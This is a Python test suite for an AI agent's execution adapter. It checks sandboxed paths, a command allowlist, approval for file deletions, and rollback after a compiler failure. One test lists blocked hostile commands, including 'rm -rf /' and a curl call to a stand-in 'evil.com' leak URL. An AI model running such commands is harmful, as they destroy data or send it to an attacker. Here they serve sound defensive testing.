"""
Phase E Comprehensive Agent Execution Test Suite
Tests Workspace Sandboxing, Command Allowlisting, Multi-file Changes,
Automatic Rollback on Verification Failure, and Approval Policies.
"""

import os
import unittest
import tempfile
from importlib.machinery import SourceFileLoader

exec_mod = SourceFileLoader("agent_executor", "ai-engine/execution/agent_executor.py").load_module()
AgentExecutionAdapter = exec_mod.AgentExecutionAdapter
FileChange = exec_mod.FileChange

class TestPhaseEAgentExecution(unittest.TestCase):

    def setUp(self):
        # Create dedicated isolated test workspace directory
        self.test_dir = tempfile.mkdtemp(prefix="sajimora_test_ws_")
        self.adapter = AgentExecutionAdapter(workspace_root=self.test_dir)

    def tearDown(self):
        if os.path.exists(self.test_dir):
            import shutil
            shutil.rmtree(self.test_dir, ignore_errors=True)

    # -------------------------------------------------------------------------
    # 1. Sandboxing & Security Invariant Tests
    # -------------------------------------------------------------------------
    def test_sandboxing_blocks_path_traversal(self):
        with self.assertRaises(PermissionError) as ctx:
            self.adapter.resolve_safe_path("../outside.sjm")
        self.assertIn("Sandboxing Violation", str(ctx.exception))

    def test_sandboxing_protects_readonly_language_repo(self):
        with self.assertRaises(PermissionError) as ctx:
            self.adapter.resolve_safe_path(r"E:\sajimora\crates\test.rs")
        self.assertIn("strictly read-only", str(ctx.exception))

    # -------------------------------------------------------------------------
    # 2. Command Allowlisting Tests
    # -------------------------------------------------------------------------
    def test_command_allowlist_permits_sjm(self):
        cmd = [exec_mod.SJM_EXE, "check", "file.sjm", "--json"]
        self.assertTrue(self.adapter.validate_command(cmd))

    def test_command_allowlist_blocks_unauthorized_commands(self):
        malicious_cmds = [
            ["rm", "-rf", "/"],
            ["curl", "http://evil.com/leak"],
            ["powershell", "-Command", "Get-Process"],
            ["cmd.exe", "/c", "dir"]
        ]
        for cmd in malicious_cmds:
            self.assertFalse(self.adapter.validate_command(cmd))
            with self.assertRaises(PermissionError):
                self.adapter.execute_allowed_command(cmd)

    # -------------------------------------------------------------------------
    # 3. Preview & Approval Tests
    # -------------------------------------------------------------------------
    def test_preview_identifies_deletions_requiring_approval(self):
        changes = [
            FileChange("models/user.sjm", "orig", "new", "modify"),
            FileChange("services/deprecated.sjm", "legacy", "", "delete")
        ]
        preview = self.adapter.preview_changes("plan_01", "refactor", changes)
        self.assertTrue(preview.requires_approval)
        self.assertEqual(len(preview.affected_files), 2)
        self.assertIn("DELETION", preview.diff_summary["services/deprecated.sjm"])

    def test_deletion_blocked_without_approval(self):
        changes = [FileChange("services/target.sjm", "content", "", "delete")]
        res = self.adapter.apply_plan_with_verification("plan_del", changes, approval_granted=False)
        self.assertEqual(res.status, "POLICY_VIOLATION")
        self.assertEqual(res.verification_verdict, "REJECTED")

    # -------------------------------------------------------------------------
    # 4. Successful Multi-File Execution with Compiler Verification
    # -------------------------------------------------------------------------
    def test_successful_multifile_execution(self):
        valid_schema = (
            "define schema UserProfile version 1:\n"
            "    username is Text\n"
            "    karma is Int\n"
        )
        valid_choices = (
            "define choices for Status:\n"
            "    Active, Inactive\n"
        )
        changes = [
            FileChange("models/profile.sjm", None, valid_schema, "create"),
            FileChange("models/status.sjm", None, valid_choices, "create")
        ]

        res = self.adapter.apply_plan_with_verification("plan_success", changes)
        self.assertEqual(res.status, "SUCCESS")
        self.assertEqual(res.verification_verdict, "PASS")
        self.assertFalse(res.rollback_performed)
        self.assertTrue(os.path.exists(os.path.join(self.test_dir, "models", "profile.sjm")))
        self.assertTrue(os.path.exists(os.path.join(self.test_dir, "models", "status.sjm")))

    # -------------------------------------------------------------------------
    # 5. Automatic Rollback on Verification Failure
    # -------------------------------------------------------------------------
    def test_automatic_rollback_on_compiler_error(self):
        original_good_code = (
            "define schema Sensor version 1:\n"
            "    sensor_id is Text\n"
        )
        target_rel = "models/sensor.sjm"
        target_abs = os.path.join(self.test_dir, "models", "sensor.sjm")
        os.makedirs(os.path.dirname(target_abs), exist_ok=True)
        with open(target_abs, "w", encoding="utf-8") as f:
            f.write(original_good_code)

        # Illegal syntax that compiler will reject
        invalid_corrupted_code = (
            "def broken_function():\n"
            "    invalid syntax !!!\n"
        )
        changes = [
            FileChange(target_rel, original_good_code, invalid_corrupted_code, "modify")
        ]

        res = self.adapter.apply_plan_with_verification("plan_fail", changes)
        self.assertEqual(res.status, "REVERTED_ON_FAILURE")
        self.assertTrue(res.rollback_performed, "Automatic rollback must be performed on verification failure")
        self.assertGreater(len(res.diagnostics), 0)

        # Verify file content was cleanly rolled back to original
        with open(target_abs, "r", encoding="utf-8") as f:
            restored_content = f.read()
        self.assertEqual(restored_content, original_good_code, "File must be restored to original state on rollback")

if __name__ == "__main__":
    unittest.main()
